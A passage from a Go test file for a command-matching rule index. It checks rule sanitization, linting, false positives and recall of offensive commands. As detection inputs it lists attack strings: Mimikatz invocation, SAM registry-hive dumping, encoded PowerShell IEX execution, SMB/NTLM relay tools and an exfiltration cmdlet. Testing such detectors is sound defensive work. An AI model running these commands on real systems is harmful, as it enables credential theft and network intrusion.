	if m := idx.AnalyzeCommand("psql -U NT -h 10.10.20.14"); len(m) != 0 {
		t.Fatalf("expected -u NT NOT to match psql -U NT, got %+v", m)
	}

	if m := idx.AnalyzeCommand("mytool --verbose"); len(m) != 1 || m[0].ID != "test-long-flag-ci" {
		t.Fatalf("expected long flag and binary name to remain case-insensitive, got %+v", m)
	}
}

func TestUnscopedShortFlagAndFragmentGate(t *testing.T) {
	rejected := []string{
		"-P 22", "-P 443", "-m 1M", "-m 2M",
		"-u system", "-u NT", `-u "NT`,
		"-s cmd", "-s -i cmd", "-s pwsh",
		"-t schtask -c", `}" -z`, `.exe -c "{`,
	}
	for _, p := range rejected {
		if isValidUnscopedPattern(p) {
			t.Errorf("expected isValidUnscopedPattern(%q) = false", p)
		}
	}

	preserved := []string{
		"powershell.exe -enc SQBFAFgA",
		"Invoke-Mimikatz",
		`reg.exe save hklm\sam`,
		"smbrelay",
		"ntlmrelay",
		"Add-Exfiltration",
		")|iex;$",
		"| IEX |",
	}
	for _, p := range preserved {
		if !isValidUnscopedPattern(p) {
			t.Errorf("expected isValidUnscopedPattern(%q) = true", p)
		}
	}

	// Compile-time tool scoping from Name when patterns are only short-flag combos.
	qemuRule, ok := sanitizeExternalRule(Rule{
		ID:       "test-qemu",
		Name:     "Potentially Suspicious Usage Of Qemu",
		Patterns: []string{"-m 1M", "-m 2M"},
	})
	if !ok || qemuRule.Tool != "qemu" {
		t.Fatalf("expected qemu rule scoped to tool=qemu, got ok=%v tool=%q", ok, qemuRule.Tool)
	}

	spRule, ok := sanitizeExternalRule(Rule{
		ID:       "test-sharpersist",
		Name:     "HackTool - SharPersist Execution",
		MatchAll: []string{"-t reg -c", "-m add"},
	})
	if !ok || spRule.Tool != "sharpersist" {
		t.Fatalf("expected sharpersist rule scoped to tool=sharpersist, got ok=%v tool=%q", ok, spRule.Tool)
	}

	// Ubiquitous benign tool named in title with only trivial flags must be dropped.
	if _, ok := sanitizeExternalRule(Rule{
		ID:       "test-netsh-trivial",
		Name:     "Suspicious Netsh Flag",
		Patterns: []string{"-f", "-c"},
	}); ok {
		t.Fatal("expected ubiquitous benign tool with only trivial flags to be dropped")
	}

	// Mixing high-signal unscoped tokens with a fragment keeps the high-signal tokens.
	relayRule, ok := sanitizeExternalRule(Rule{
		ID:       "test-relay-mixed",
		Name:     "Potential SMB Relay Attack Tool Execution",
		Patterns: []string{"smbrelay", "ntlmrelay", ".exe -t * -p"},
	})
	if !ok || len(relayRule.Patterns) != 2 {
		t.Fatalf("expected mixed relay rule to keep smbrelay/ntlmrelay and drop fragment, got ok=%v pats=%v", ok, relayRule.Patterns)
	}
}

func TestLintIndex_GateAndCompiledKBRegressions(t *testing.T) {
	if issues := LintIndex(DefaultIndex()); len(issues) != 0 {
		t.Fatalf("expected 0 LintIndex issues on DefaultIndex(), got %+v", issues)
	}

	badIdx := NewIndex([]Rule{
		{ID: "bad-or", Name: "Bad OR", Patterns: []string{"-m 1M", `}" -z`, `.exe -c "{`}},
		{ID: "bad-ma", Name: "Bad MatchAll", MatchAll: []string{"-t reg -c", "-m add"}},
	})
	if issues := LintIndex(badIdx); len(issues) < 4 {
		t.Fatalf("expected >= 4 LintIndex issues on synthetic bad index, got %d: %+v", len(issues), issues)
	}

	home, err := os.UserHomeDir()
	if err != nil {
		t.Fatal(err)
	}
	bundlePath := filepath.Join(home, ".aits", "opsec-kb", "compiled-kb.json")
	if _, err := os.Stat(bundlePath); os.IsNotExist(err) {
		t.Skipf("compiled bundle not present at %s", bundlePath)
	}

	idx, err := LoadIndex(bundlePath)
	if err != nil {
		t.Fatalf("LoadIndex(%s) failed: %v", bundlePath, err)
	}
	if issues := LintIndex(idx); len(issues) != 0 {
		t.Fatalf("expected 0 LintIndex issues on %s, got %d (first: %+v)", bundlePath, len(issues), issues[0])
	}

	fpCmds := []string{
		"curl -m 1M https://10.10.20.14",
		"psql -U ntdb -h 10.10.20.14",
		"psql -U nt -c whoami",
		"nmap -sS -T2 -p 22,80,443 10.10.20.14",
	}
	forbidden := []string{"qemu", "runas", "plink", "smb relay", "smbrelay"}
	for _, cmd := range fpCmds {
		for _, m := range idx.AnalyzeCommand(cmd) {
			nl := strings.ToLower(m.Name)
			tl := strings.ToLower(m.Tool)
			for _, bad := range forbidden {
				if strings.Contains(nl, bad) || strings.Contains(tl, bad) {
					t.Errorf("command %q false-positived on %q (id=%s tool=%q name=%q)", cmd, bad, m.ID, m.Tool, m.Name)
				}
			}
		}
	}

	recallCmds := []string{
		"powershell.exe -enc SQBFAFgA",
		"Invoke-Mimikatz",
		`reg.exe save hklm\sam c:\temp\sam`,
		"smbrelay",
		"ntlmrelay",
		"Add-Exfiltration",
	}
	for _, cmd := range recallCmds {
		if m := idx.AnalyzeCommand(cmd); len(m) == 0 {
			t.Errorf("expected offensive recall match for %q in compiled KB, got 0", cmd)
		}
	}
}
